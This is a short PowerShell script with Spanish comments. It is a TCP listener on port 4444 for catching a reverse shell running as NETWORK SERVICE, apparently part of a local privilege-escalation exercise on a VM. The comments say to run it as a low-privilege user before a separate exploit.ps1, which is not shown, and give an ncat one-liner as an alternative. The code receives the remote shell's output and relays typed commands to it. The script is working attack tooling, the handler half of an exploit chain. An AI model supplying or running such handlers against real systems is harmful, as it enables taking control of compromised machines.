# === Listener TCP minimo (para coger el shell de NETWORK SERVICE en la MISMA VM) ===
# Ejecutar como 'lowpriv' en una consola aparte ANTES de exploit.ps1.
# Alternativa robusta si tienes ncat:  ncat -lvnp 4444
$port = 4444
$listener = New-Object System.Net.Sockets.TcpListener([System.Net.IPAddress]::Any, $port)
$listener.Start()
Write-Host "[*] Escuchando en 0.0.0.0:$port ... (Ctrl+C para salir)" -ForegroundColor Cyan
$client = $listener.AcceptTcpClient()
Write-Host "[+] Shell recibido (deberia ser NETWORK SERVICE)." -ForegroundColor Green
$stream = $client.GetStream()
$writer = New-Object IO.StreamWriter($stream); $writer.AutoFlush = $true
$buf = New-Object byte[] 8192
try {
    while ($client.Connected) {
        Start-Sleep -Milliseconds 300
        while ($stream.DataAvailable) {
            $n = $stream.Read($buf, 0, $buf.Length)
            Write-Host -NoNewline ([Text.Encoding]::ASCII).GetString($buf, 0, $n)
        }
        $cmd = Read-Host
        if ($cmd -eq 'exit') { break }
        $writer.WriteLine($cmd)
    }
} finally { $client.Close(); $listener.Stop() }
